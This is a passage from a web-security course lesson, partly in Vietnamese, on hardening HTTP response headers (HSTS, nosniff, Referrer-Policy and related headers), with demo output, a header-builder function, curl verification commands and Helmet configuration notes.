     -&gt; Trình duyệt tự nâng HTTPS trước khi ra mạng : true
     -&gt; Giao thức gửi ra mạng : https:
     -&gt; Kẻ xấu chặn SSL Strip : false

[2A] Tệp avatar-note.txt thiếu Content-Type (hoặc trình duyệt đời cũ) VÀ THIẾU nosniff:
     -&gt; Trình duyệt xử lý như : text/html (sniffed!)
     -&gt; Script XSS có chạy?   : true (mô phỏng khi thiếu Content-Type / trình duyệt cũ)
[2B] Cùng tệp đó nhưng CÓ Content-Type: text/plain; charset=utf-8 + nosniff:
     -&gt; Trình duyệt xử lý như : text/plain; charset=utf-8
     -&gt; Script XSS có chạy?   : false

[3A] Bấm link ngoài từ trang /reset-password với Referrer-Policy: unsafe-url:
     -&gt; Server ngoài thấy Referer : https://app.labflow.vn/reset-password?token=rst_live_99a8f2c1&amp;email=an@fpt.edu.vn
[3B] Với Referrer-Policy: strict-origin-when-cross-origin (chuẩn chung):
     -&gt; Server ngoài thấy Referer : https://app.labflow.vn/
[3C] Với Referrer-Policy: no-referrer (dành riêng cho trang chứa token):
     -&gt; Server ngoài thấy Referer : (không gửi Referer)</div>
<p>Read those three pairs side by side. Notice how in <strong>[1B]</strong>, the browser never even touches <code>http:</code> on the wire — the upgrade happens internally. In <strong>[2B]</strong>, returning an explicit <code>Content-Type</code> alongside <code>X-Content-Type-Options: nosniff</code> stops MIME sniffing completely. <em>Important accuracy note on <strong>[2A]</strong>:</em> modern Chrome, Firefox, and Safari will <strong>not</strong> sniff a clearly declared <code>Content-Type: text/plain; charset=utf-8</code> response into <code>text/html</code>; <code>[2A]</code> simulates what happens when <code>Content-Type</code> is missing/ambiguous or on legacy browsers (such as older IE), while on modern browsers <code>nosniff</code> also actively blocks <code>&lt;script&gt;</code>/<code>&lt;link&gt;</code> tags from executing non-JS/non-CSS responses (see Section 3). And in <strong>[3B]</strong> and <strong>[3C]</strong>, the secret reset token <code>rst_live_99a8f2c1</code> is completely stripped before the request ever reaches <code>partner-docs.example</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Sending <code>Strict-Transport-Security</code> over plain HTTP is ignored, yet sending it on local HTTPS can still lock every <code>localhost</code> port!</strong> According to RFC 6797, browsers MUST silently ignore any <code>Strict-Transport-Security</code> header received over an unencrypted HTTP connection (or over HTTPS with an invalid certificate) — otherwise a Wi-Fi attacker could forge HSTS headers to lock users out of sites. So why do teams still avoid enabling HSTS in local dev? Because <strong>HSTS is scoped to the hostname, NOT the port</strong>: if you run even one local HTTPS dev server (for example <code>https://localhost:8443</code> with a locally trusted certificate) that emits HSTS, your browser caches HSTS for <code>localhost</code> and forces <em>every other</em> <code>http://localhost:3000</code> or <code>http://localhost:5173</code> project onto HTTPS! Only enable HSTS when <code>NODE_ENV === 'production'</code> (over valid HTTPS).</p></div>

<h3>3. Deep dive into the three core pillars: HSTS, X-Content-Type-Options: nosniff, and Referrer-Policy</h3>

<h4>Pillar 1 — Strict-Transport-Security (HSTS, RFC 6797)</h4>
<p>The syntax of HSTS is compact, but every single directive carries real operational weight:</p>
<pre><code class="language-http">Strict-Transport-Security: max-age=31536000; includeSubDomains; preload</code></pre>
<ul>
  <li><code>max-age=31536000</code>: tells the browser to enforce HTTPS-only for <strong>31,536,000 seconds</strong> (exactly 1 year). Every subsequent valid HTTPS visit refreshes this timer.</li>
  <li><code>includeSubDomains</code>: applies the same HTTPS-only rule to <em>every</em> subdomain under the host (<code>api.labflow.vn</code>, <code>admin.labflow.vn</code>, <code>staging.labflow.vn</code>, <code>mail.labflow.vn</code>).</li>
  <li><code>preload</code>: signals your intent to submit the domain to the browser-maintained <strong>HSTS Preload List</strong> (used by Chrome, Firefox, Edge, Safari) so even a user&#39;s <em>very first</em> visit — closing the <strong>TOFU</strong> (<em>Trust On First Use</em>) gap — forces HTTPS without ever sending one plain HTTP packet. (Note: adding the word <code>preload</code> to the header alone does not automatically enroll your site; you must submit the domain at <code>hstspreload.org</code> and meet all eligibility criteria, including a minimum 1-year <code>max-age</code> — MDN recommends 2 years, <code>63072000</code> — plus <code>includeSubDomains</code>, <code>preload</code>, and an HTTP-to-HTTPS redirect. For how the TLS handshake itself works underneath, see optional further reading in the <a href="/courses/networking-for-developers">Networking for Developers</a> course.)</li>
</ul>
<p>In addition to auto-upgrading <code>http://</code> to <code>https://</code>, HSTS activates a second critical lock: if a Wi-Fi attacker presents a fake or self-signed TLS certificate, the browser removes the <em>"Advanced -&gt; Proceed anyway"</em> bypass button completely — users cannot accidentally click past a certificate warning.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-4-header-a1.webp" alt="Comparison of an SSL stripping attack on public Wi-Fi without HSTS versus HSTS browser protection, where the browser upgrades HTTP to an encrypted HTTPS tunnel before any packet leaves the device."></p>
<p><em>Above:</em> Without HSTS (left), a Wi-Fi attacker strips HTTPS on the first plain HTTP request and intercepts credentials in the middle. With HSTS cached or preloaded (right), the browser upgrades to an encrypted tunnel before any packet leaves the laptop, shutting the middle proxy out.</p>

<p><strong>Safe HSTS rollout roadmap</strong> — follow these 4 phases so you never accidentally lock your own team out of an HTTP-only internal subdomain:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Phase 1</span><span class="lz-t">5-minute canary (max-age=300)</span><span class="lz-d">Enable <code>Strict-Transport-Security: max-age=300</code> (without <code>includeSubDomains</code>). Confirm TLS certificates and HTTPS redirects work cleanly. If anything breaks, the lock expires in 5 minutes.</span></div>
  <div class="lz-step"><span class="lz-k">Phase 2</span><span class="lz-t">Audit every subdomain</span><span class="lz-d">Check your DNS records (<code>staging.*</code>, <code>docs.*</code>, <code>dev.*</code>, <code>mail.*</code>). Ensure <strong>every single</strong> subdomain serves valid HTTPS before adding <code>includeSubDomains</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Phase 3</span><span class="lz-t">Scale to 1 week, then 1 year</span><span class="lz-d">Raise to <code>max-age=604800; includeSubDomains</code> (1 week), monitor logs for broken services, then promote to <code>max-age=31536000; includeSubDomains</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Phase 4</span><span class="lz-t">Preload only when permanent</span><span class="lz-d">Add <code>; preload</code> and submit to the HSTS Preload List only when you are certain the entire domain family will stay HTTPS permanently.</span></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — Jumping straight to <code>max-age=31536000; includeSubDomains; preload</code> on day one.</strong> If you have a forgotten subdomain like <code>old-demo.labflow.vn</code> running on plain HTTP, adding <code>includeSubDomains</code> immediately blocks every visitor&#39;s browser from opening it for an entire year! Worse, if you submit to the HSTS Preload List and later need to undo it, removal takes months because the preload list is compiled directly into browser releases. Always roll out HSTS in stages — and remember your emergency rollback header for non-preloaded domains is <code>Strict-Transport-Security: max-age=0</code> served over valid HTTPS.</p></div>

<h4>Pillar 2 — X-Content-Type-Options: nosniff</h4>
<p><strong>MIME sniffing</strong> (<em>content sniffing</em>) is a browser behavior where the browser inspects the raw bytes of a response and tries to guess its type when <code>Content-Type</code> is missing or ambiguous (and historically, older browsers like legacy IE even sniffed declared <code>text/plain</code>). That sounds helpful — until an attacker uploads a crafted <code>report.txt</code> or a <strong>polyglot file</strong> (a file valid as both a text/image format and HTML/JavaScript) to an endpoint that omits or mislabels <code>Content-Type</code>, turning a simple upload feature into a Stored XSS vulnerability!</p>
<p>Sending <code>X-Content-Type-Options: nosniff</code> accepts only one valid value (<code>nosniff</code>) and enforces two strict rules on every modern browser: (1) never guess a different MIME type from the bytes, and (2) block <code>&lt;script&gt;</code> tags whose response does not have a JavaScript MIME type and block <code>&lt;link rel="stylesheet"&gt;</code> tags whose response is not <code>text/css</code>. <strong>Concrete example on modern Chrome/Firefox:</strong> suppose an attacker injects or references <code>&lt;script src="/api/data.json"&gt;&lt;/script&gt;</code> (or <code>&lt;script src="/uploads/avatar-note.txt"&gt;&lt;/script&gt;</code>) where the response body contains valid JS syntax. Without <code>nosniff</code>, browsers can still attempt to run it as JavaScript; <em>with</em> <code>nosniff</code>, the browser sees <code>Content-Type: application/json</code> (not a JS MIME type) and refuses to execute the script! <strong>Crucial caveat — defense-in-depth fallback layer, not a solo fix:</strong> for untrusted user uploads, setting <code>Content-Type: application/octet-stream</code> plus <code>Content-Disposition: attachment</code> already instructs modern browsers to download the file rather than render it, so <code>nosniff</code> acts as a <strong>defense-in-depth fallback layer</strong> (protecting against missing/ambiguous types, legacy clients, and cross-type <code>&lt;script&gt;</code>/<code>&lt;link&gt;</code> inclusion). Never think <code>nosniff</code> alone is enough: if your server carelessly returns <code>Content-Type: text/html</code> for an uploaded SVG or HTML file, <code>nosniff</code> will dutifully trust your server and render the HTML! (We cover magic-byte validation and safe upload storage in full in <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>.)</p>

<h4>Pillar 3 — Referrer-Policy</h4>
<p>A fun historical trivia fact interviewers love: the HTTP request header is spelled <code>Referer</code> (missing one <code>r</code> — a typo baked into the 1996 HTTP/1.0 RFC that became permanent), while the modern response header that controls it is spelled correctly as <code>Referrer-Policy</code> (two <code>r</code>s). Every time a user clicks a link, submits a form, or loads an external image/script, the browser decides what to put in <code>Referer</code> based on your <code>Referrer-Policy</code>:</p>
<table>
  <thead>
    <tr>
      <th><code>Referrer-Policy</code> value</th>
      <th>Same-origin (HTTPS -&gt; HTTPS)</th>
      <th>Cross-origin (HTTPS -&gt; HTTPS)</th>
      <th>Downgrade (HTTPS -&gt; HTTP)</th>
      <th>When to use</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>no-referrer</code></td>
      <td>Nothing sent</td>
      <td>Nothing sent</td>
      <td>Nothing sent</td>
      <td><strong>Best for sensitive pages</strong> (password reset, invite links, admin panels, medical/student records)</td>
    </tr>
    <tr>
      <td><code>strict-origin-when-cross-origin</code></td>
      <td>Full URL (origin + path + query)</td>
      <td><strong>Origin only</strong> (<code>https://app.labflow.vn/</code>)</td>
      <td>Nothing sent</td>
      <td><strong>Recommended default</strong> for general web apps: keeps analytics/CSRF checks working while stripping paths &amp; query tokens cross-origin</td>
    </tr>
    <tr>
      <td><code>same-origin</code></td>
      <td>Full URL</td>
      <td>Nothing sent</td>
      <td>Nothing sent</td>
      <td>Great for private SaaS dashboards or internal tools where external sites should not even know your domain</td>
    </tr>
    <tr>
      <td><code>strict-origin</code></td>
      <td>Origin only</td>
      <td>Origin only</td>
      <td>Nothing sent</td>
      <td>When you want origin attribution everywhere without ever exposing paths</td>
    </tr>
    <tr>
      <td><code>unsafe-url</code></td>
      <td>Full URL</td>
      <td><strong>Full URL (leaks path &amp; query!)</strong></td>
      <td><strong>Full URL over cleartext HTTP!</strong></td>
      <td><strong>NEVER use</strong> — leaks tokens, user IDs, and private paths to third parties and Wi-Fi sniffers</td>
    </tr>
  </tbody>
</table>
<p><strong>Design rule to pair with <code>Referrer-Policy</code>:</strong> never put secrets (session IDs, API keys, password-reset tokens) in URL query strings if you can avoid it — URLs also leak into browser history, server access logs, and reverse-proxy logs. When a token must appear in a link (like an email verification link), immediately redirect to a clean URL after consuming/storing the token, AND send <code>Referrer-Policy: no-referrer</code> on that route. Also note: even though modern browsers now default to <code>strict-origin-when-cross-origin</code>, your server should still send <code>Referrer-Policy</code> explicitly so older browsers and mobile WebViews behave consistently, sensitive routes get tightened to <code>no-referrer</code>, and automated security audits pass cleanly.</p>
<p><strong>HTML-level fallback (when you cannot edit server headers, or for individual outbound links):</strong> On static hosts where custom HTTP headers are unavailable, set a page-wide policy inside <code>&lt;head&gt;</code> with <code>&lt;meta name="referrer" content="strict-origin-when-cross-origin"&gt;</code> (or <code>content="no-referrer"</code> on sensitive pages). For individual outbound links or external images, you can override the page policy per element with <code>&lt;a href=&quot;https://partner-docs.example/guide&quot; target=&quot;_blank&quot; rel=&quot;noopener noreferrer&quot;&gt;</code> (<code>rel="noreferrer"</code> strips the <code>Referer</code> header and implies <code>noopener</code>) or <code>&lt;img src="https://cdn.example/logo.png" referrerpolicy="no-referrer"&gt;</code>. Keep the HTTP <code>Referrer-Policy</code> header as your primary baseline so redirects, APIs, and non-HTML responses stay covered too.</p>

<h3>4. The complete production Security Headers checklist (and deprecated headers to avoid)</h3>
<p>Beyond the three core headers in the outline, a production backend engineer needs the complete checklist in one glance — including headers already taught earlier in this course (so you see how every piece fits together) and legacy headers you must stop copying from outdated blog posts:</p>

<table>
  <thead>
    <tr>
      <th>Header</th>
      <th>Recommended production value</th>
      <th>What it stops / why it matters</th>
      <th>Where taught</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>Strict-Transport-Security</code></td>
      <td><code>max-age=31536000; includeSubDomains</code> (roll out in stages; add <code>; preload</code> only when permanent)</td>
      <td>Blocks SSL stripping / HTTP downgrade &amp; prevents clicking past TLS errors</td>
      <td><strong>This lesson</strong></td>
    </tr>
    <tr>
      <td><code>X-Content-Type-Options</code></td>
      <td><code>nosniff</code></td>
      <td>Stops MIME sniffing XSS on uploads, plain text, and JSON APIs</td>
      <td><strong>This lesson</strong></td>
    </tr>
    <tr>
      <td><code>Referrer-Policy</code></td>
      <td><code>strict-origin-when-cross-origin</code> (or <code>no-referrer</code> on token/admin routes)</td>
      <td>Prevents leaking paths, user IDs, and query tokens to external sites</td>
      <td><strong>This lesson</strong></td>
    </tr>
    <tr>
      <td><code>Content-Security-Policy</code></td>
      <td>Strict nonce/hash CSP for HTML (<em>Demo 2 below uses simplified <code>script-src 'self'</code> for readability; nonce/hash CSP is taught in <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a></em>); <code>default-src 'none'; frame-ancestors 'none'</code> for JSON APIs</td>
      <td>Second line of defense against XSS + modern anti-Clickjacking</td>
      <td><a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">2.4</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">5.3</a></td>
    </tr>
    <tr>
      <td><code>X-Frame-Options</code></td>
      <td><code>DENY</code> (or <code>SAMEORIGIN</code> only if self-framing is required)</td>
      <td>Legacy browser fallback against Clickjacking alongside <code>frame-ancestors</code></td>
      <td><a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">5.3</a></td>
    </tr>
    <tr>
      <td><code>Permissions-Policy</code></td>
      <td><code>camera=(), microphone=(), geolocation=(), payment=(), usb=()</code></td>
      <td>Disables unused browser hardware APIs so XSS or third-party embeds cannot request webcam/mic/GPS</td>
      <td><strong>This lesson</strong></td>
    </tr>
    <tr>
      <td><code>Cross-Origin-Opener-Policy</code></td>
      <td><code>same-origin</code> (or <code>same-origin-allow-popups</code> if using OAuth popups)</td>
      <td>Isolates browsing context group, prevents cross-origin <code>window.opener</code> manipulation &amp; side-channel leaks</td>
      <td><strong>This lesson</strong></td>
    </tr>
    <tr>
      <td><code>Cross-Origin-Resource-Policy</code></td>
      <td><code>same-origin</code> (or <code>same-site</code> for shared asset subdomains)</td>
      <td>Blocks other origins from embedding your sensitive endpoints/assets via <code>&lt;img&gt;</code>/<code>&lt;script&gt;</code></td>
      <td><strong>This lesson</strong></td>
    </tr>
    <tr>
      <td><code>Cache-Control</code> (private routes)</td>
      <td><code>no-store</code></td>
      <td>Prevents shared PCs (school labs, internet cafes) or proxies from caching personal account/API responses</td>
      <td><strong>This lesson</strong></td>
    </tr>
    <tr>
      <td><code>X-Powered-By</code> &amp; <code>Server</code> version</td>
      <td><strong>Remove / suppress</strong> (<code>app.disable('x-powered-by')</code>, Nginx <code>server_tokens off;</code>)</td>
      <td>Reduces easy fingerprinting (stops broadcasting exact Express/Nginx patch versions to automated scanners)</td>
      <td><strong>This lesson</strong></td>
    </tr>
    <tr>
      <td><code>X-XSS-Protection</code> (deprecated)</td>
      <td><code>0</code> (or omit — <strong>NEVER</strong> set <code>1; mode=block</code>)</td>
      <td>Legacy XSSAuditor filters were removed from modern browsers and could introduce XS-Leaks; use CSP instead</td>
      <td><strong>This lesson</strong></td>
    </tr>
  </tbody>
</table>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-4-header-a2.webp" alt="Layered HTTP security headers traveling from reverse proxy and application server to the browser, where each response header activates a built-in browser defense mechanism."></p>
<p><em>Above:</em> Security headers work as a coordinated stack: the reverse proxy (Nginx) and application server stamp each HTTP envelope with complementary badges, and the browser snaps each header into its own built-in enforcement slot.</p>

<p><strong>Who sets which header on a real VPS (Nginx + Docker + Node/Spring)?</strong> Splitting responsibilities cleanly avoids duplicate conflicting headers:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Edge / Nginx (TLS termination)</span><span class="lz-v">Owns HTTPS redirect (<code>301</code>), <code>Strict-Transport-Security ... always</code>, <code>server_tokens off;</code>, and static-file <code>X-Content-Type-Options: nosniff</code> so even <code>502</code>/<code>504</code> error pages stay protected.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · App middleware (Helmet / Spring Security)</span><span class="lz-v">Owns dynamic per-request <code>Content-Security-Policy</code> (with nonces), <code>Referrer-Policy</code>, <code>Permissions-Policy</code>, <code>X-Frame-Options</code>, <code>COOP</code>/<code>CORP</code>, <code>X-XSS-Protection: 0</code>, and strips <code>X-Powered-By</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Route-specific overrides</span><span class="lz-v">Tightens sensitive routes (<code>/reset-password</code> -&gt; <code>Referrer-Policy: no-referrer</code>; authenticated pages &amp; APIs -&gt; <code>Cache-Control: no-store</code>; JSON APIs -&gt; <code>CSP: default-src 'none'; frame-ancestors 'none'</code>).</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · CI &amp; Automated Tests</span><span class="lz-v">Runs <code>node --test</code> and post-deploy <code>curl</code> assertions on <code>200</code>, <code>301</code>, and <code>404</code> routes so a config refactor never silently drops headers.</span></div>
</div>

<p>Now run <strong>Demo 2</strong> (<code>chay/sec-5-4-header/02-checklist-header-chuan.mjs</code>) to inspect the exact HTTP/1.1 wire header blocks produced by LabFlow before vs. after hardening — across <code>/dashboard</code>, <code>/reset-password</code>, and a <code>404</code> route:</p>
<pre><code class="language-bash">node chay/sec-5-4-header/02-checklist-header-chuan.mjs</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-5-4-header/02-checklist-header-chuan.mjs (core builder)</span>
export function buildHardenedHeaders({
  isHttps = true,
  contentType = 'text/html; charset=utf-8',
  isApi = false,
  isPrivate = true,
  strictNoReferrer = false,
  hstsMaxAge = 31_536_000,
  includeSubDomains = true,
  preload = false,
} = {}) {
  const headers = {
    'Content-Type': contentType,
    'X-Content-Type-Options': 'nosniff',
    'Referrer-Policy': strictNoReferrer ? 'no-referrer' : 'strict-origin-when-cross-origin',
    'Permissions-Policy': DEFAULT_PERMISSIONS_POLICY,
    'Content-Security-Policy': isApi ? API_CSP : BASE_HTML_CSP,
    'X-Frame-Options': 'DENY',
    'Cross-Origin-Opener-Policy': 'same-origin',
    'Cross-Origin-Resource-Policy': 'same-origin',
    'X-XSS-Protection': '0',
  };

  if (isHttps) {
    let hsts = &#96;max-age=&#36;{hstsMaxAge}&#96;;
    if (includeSubDomains) hsts += '; includeSubDomains';
    if (preload) hsts += '; preload';
    headers['Strict-Transport-Security'] = hsts;
  }
  if (isPrivate) {
    headers['Cache-Control'] = 'no-store';
  }
  return headers;
}</code></pre>
<div class="out">=== DEMO 2: SO SÁNH HTTP RESPONSE HEADERS (TRƯỚC VS SAU KHI TĂNG CỨNG) ===

--- [TRƯỚC] GET /dashboard (bản mặc định thiếu bảo vệ) ---
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Powered-By: Express 4.18.2
Server: nginx/1.24.0 (Ubuntu)
X-XSS-Protection: 1; mode=block
Referrer-Policy: unsafe-url

--- [SAU] GET /dashboard (HTTPS production) ---
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
X-Frame-Options: DENY
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
X-XSS-Protection: 0
Strict-Transport-Security: max-age=31536000; includeSubDomains
Cache-Control: no-store

--- [SAU] GET /reset-password (nâng Referrer-Policy lên no-referrer) ---
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Content-Type-Options: nosniff
Referrer-Policy: no-referrer
Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
X-Frame-Options: DENY
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
X-XSS-Protection: 0
Strict-Transport-Security: max-age=31536000; includeSubDomains
Cache-Control: no-store

--- [SAU] GET /does-not-exist (404 vẫn giữ đủ header bảo mật) ---
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
Content-Security-Policy: default-src 'none'; frame-ancestors 'none'
X-Frame-Options: DENY
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
X-XSS-Protection: 0
Strict-Transport-Security: max-age=31536000; includeSubDomains
Cache-Control: no-store</div>
<p><em>Note on CSP in Demo 2:</em> to keep the wire output short and easy to compare, Demo 2 uses a simplified <code>script-src 'self'</code> baseline; in production HTML apps, upgrade to a Strict CSP with per-request nonces or hashes as covered in <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Copy-pasting <code>X-XSS-Protection: 1; mode=block</code> or breaking Google OAuth popups with strict <code>COOP: same-origin</code>.</strong> Two real surprises hit developers after turning on Helmet or copying an old Nginx snippet: (1) <code>X-XSS-Protection: 1; mode=block</code> is <strong>deprecated</strong> — OWASP and Helmet v4+ explicitly set <code>X-XSS-Protection: 0</code> so legacy XSS filters cannot be abused for side-channel XS-Leaks; (2) if your frontend signs users in using a third-party OAuth popup window (like Google Sign-In popup) that calls <code>window.opener.postMessage(...)</code>, <code>Cross-Origin-Opener-Policy: same-origin</code> severs <code>window.opener</code> and breaks login! On routes that launch OAuth popups, switch COOP to <code>same-origin-allow-popups</code> and test the full login flow before shipping.</p></div>

<h3>5. Verifying every header with <code>curl</code> — reading raw output and automating your audit</h3>
<p>Never trust "I think Helmet is mounted" or "I edited <code>nginx.conf</code>." Always inspect the actual bytes leaving your server with <code>curl</code> (pre-installed on macOS, Linux, and modern Windows; on Windows PowerShell 5.1, type <code>curl.exe</code> so PowerShell does not alias <code>curl</code> to <code>Invoke-WebRequest</code>). Because many students see <code>curl</code> flags for the first time, here is the exact mini-cheat-sheet for security header checks:</p>
<ul>
  <li><code>curl -sI URL</code>: <code>-s</code> hides the progress meter; <code>-I</code> sends an HTTP <code>HEAD</code> request and prints <em>only</em> the status line and response headers.</li>
  <li><code>curl -s -D - -o /dev/null URL</code>: sends a real <code>GET</code> request, dumps all response headers to stdout (<code>-D -</code>), and discards the HTML/JSON body (<code>-o /dev/null</code> — on Windows PowerShell use <code>-o NUL</code>). <strong>Why this matters:</strong> some APIs or frameworks return <code>405 Method Not Allowed</code> or different headers on <code>HEAD</code>, so <code>-D - -o /dev/null</code> shows the true <code>GET</code> headers!</li>
  <li><code>curl -sIL URL</code>: adds <code>-L</code> (follow redirects) so you can start at <code>http://yourdomain.com</code> and verify BOTH the <code>301 Moved Permanently</code> redirect to <code>https://</code> AND the <code>Strict-Transport-Security</code> header on the final <code>200 OK</code> HTTPS hop!</li>
</ul>
<p>On your own machine, you can start the included local inspection server <code>chay/sec-5-4-header/05-server-kiem-bang-curl.mjs</code> in Terminal 1 and run real <code>curl</code> commands against <code>127.0.0.1:18564</code> in Terminal 2 (the snippet below is for running live on your laptop; it shares the exact handlers verified in Demo 2 &amp; Demo 3):</p>
<pre><code class="language-bash"><span class="tok-comment"># Terminal 1: start local LabFlow header server (127.0.0.1:18564)</span>
node chay/sec-5-4-header/05-server-kiem-bang-curl.mjs

<span class="tok-comment"># Terminal 2: compare vulnerable vs hardened routes with curl</span>
curl -sI http://127.0.0.1:18564/vulnerable/dashboard
curl -sI -H "X-Forwarded-Proto: https" http://127.0.0.1:18564/hardened/dashboard
curl -s -D - -o /dev/null -H "X-Forwarded-Proto: https" http://127.0.0.1:18564/hardened/reset-password
curl -sI -H "X-Forwarded-Proto: https" http://127.0.0.1:18564/hardened/not-found

<span class="tok-comment"># Quick filter for a real HTTPS site you own (checks redirect chain + key headers)</span>
curl -sIL https://your-own-domain.example/ | grep -iE '^(http/|location:|strict-transport-security:|x-content-type-options:|referrer-policy:|content-security-policy:|x-frame-options:|permissions-policy:|cache-control:|x-powered-by:|server:)'</code></pre>
<p><strong>Online self-check tools (a classic interview question):</strong> once your <em>own</em> public HTTPS domain is deployed, you can also run a quick grade-A/A+ header check with <code>securityheaders.com</code> or <strong>MDN HTTP Observatory</strong> (formerly Mozilla Observatory, at <code>developer.mozilla.org/en-US/observatory</code>) to spot missing headers or weak TLS/cookie settings visually. Remember our rule: <strong>only scan domains you own or have explicit written permission to test</strong>.</p>
<p>Reading 10 headers by eye on every deploy is tedious and error-prone. That is why <strong>Demo 3</strong> (<code>chay/sec-5-4-header/03-kiem-tra-header-nhu-curl.mjs</code>) parses raw HTTP header blocks (the exact text format printed by <code>curl -sI</code>) and grades all 10 checklist items automatically:</p>
<pre><code class="language-bash">node chay/sec-5-4-header/03-kiem-tra-header-nhu-curl.mjs</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-5-4-header/03-kiem-tra-header-nhu-curl.mjs (excerpt)</span>
export function parseRawHeaders(rawBlock) {
  const map = new Map();
  const lines = rawBlock.split(/&#92;r?&#92;n/);
  const statusLine = lines.shift() || '';
  for (const line of lines) {
    const idx = line.indexOf(':');
    if (idx &lt;= 0) continue;
    map.set(line.slice(0, idx).trim().toLowerCase(), line.slice(idx + 1).trim());
  }
  return { statusLine, headers: map };
}</code></pre>
<div class="out">=== KIỂM BẢN LỖI: GET /dashboard (HTTP/1.1 200 OK) =&gt; FAIL [0/10] ===
  [FAIL] Strict-Transport-Security: THIẾU (rủi ro SSL stripping)
  [FAIL] X-Content-Type-Options: THIẾU (rủi ro MIME sniffing)
  [FAIL] Referrer-Policy: unsafe-url
  [FAIL] Content-Security-Policy: THIẾU
  [FAIL] X-Frame-Options: THIẾU
  [FAIL] Permissions-Policy: THIẾU
  [FAIL] Cross-Origin-Opener-Policy: THIẾU
  [FAIL] Cache-Control (private): THIẾU no-store trên trang có dữ liệu cá nhân
  [FAIL] X-XSS-Protection (deprecated): Đang đặt "1; mode=block" (nên đặt 0 hoặc bỏ)
  [FAIL] No Version Leak (X-Powered-By/Server): LỘ: X-Powered-By="Express 4.18.2", Server="nginx/1.24.0 (Ubuntu)"

=== KIỂM BẢN VÁ : GET /dashboard (HTTP/1.1 200 OK) =&gt; PASS [10/10] ===
  [PASS] Strict-Transport-Security: max-age=31536000; includeSubDomains
  [PASS] X-Content-Type-Options: nosniff
  [PASS] Referrer-Policy: strict-origin-when-cross-origin
  [PASS] Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
  [PASS] X-Frame-Options: DENY
  [PASS] Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
  [PASS] Cross-Origin-Opener-Policy: same-origin
  [PASS] Cache-Control (private): no-store
  [PASS] X-XSS-Protection (deprecated): đã tắt bộ lọc cũ ("0")
  [PASS] No Version Leak (X-Powered-By/Server): sạch (không lộ phiên bản)

=== KIỂM TRANG 404: GET /missing (HTTP/1.1 404 Not Found) =&gt; PASS [10/10] ===
  [PASS] Strict-Transport-Security: max-age=31536000; includeSubDomains
  [PASS] X-Content-Type-Options: nosniff
  [PASS] Referrer-Policy: strict-origin-when-cross-origin
  [PASS] Content-Security-Policy: default-src 'none'; frame-ancestors 'none'
  [PASS] X-Frame-Options: DENY
  [PASS] Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
  [PASS] Cross-Origin-Opener-Policy: same-origin
  [PASS] Cache-Control (private): no-store
  [PASS] X-XSS-Protection (deprecated): đã tắt bộ lọc cũ ("0")
  [PASS] No Version Leak (X-Powered-By/Server): sạch (không lộ phiên bản)</div>

<h3>6. Production configuration: Express (Helmet), Next.js, Nginx — and Over in Spring Boot (Java)</h3>
<p>The four snippets below are illustrative production configs (not executed inside this zero-dependency sandbox; they implement the exact header policy verified in Demo 2 and Demo 3).</p>

<h4>Express + <code>helmet</code> (Node.js / TypeScript)</h4>
<p>Calling <code>helmet()</code> already sets <code>X-Content-Type-Options: nosniff</code>, <code>X-XSS-Protection: 0</code>, <code>Cross-Origin-Opener-Policy: same-origin</code>, <code>Cross-Origin-Resource-Policy: same-origin</code>, <code>Referrer-Policy: no-referrer</code>, <code>X-Frame-Options: SAMEORIGIN</code>, HSTS, a baseline CSP, and removes <code>X-Powered-By</code>. You still explicitly customize CSP for your app, enable HSTS only when <code>NODE_ENV === 'production'</code>, tighten <code>xFrameOptions</code> to <code>deny</code>, add a 4-line <code>Permissions-Policy</code> middleware (Helmet does not send <code>Permissions-Policy</code> by default), and add <code>Cache-Control: no-store</code> on authenticated API routes.</p>
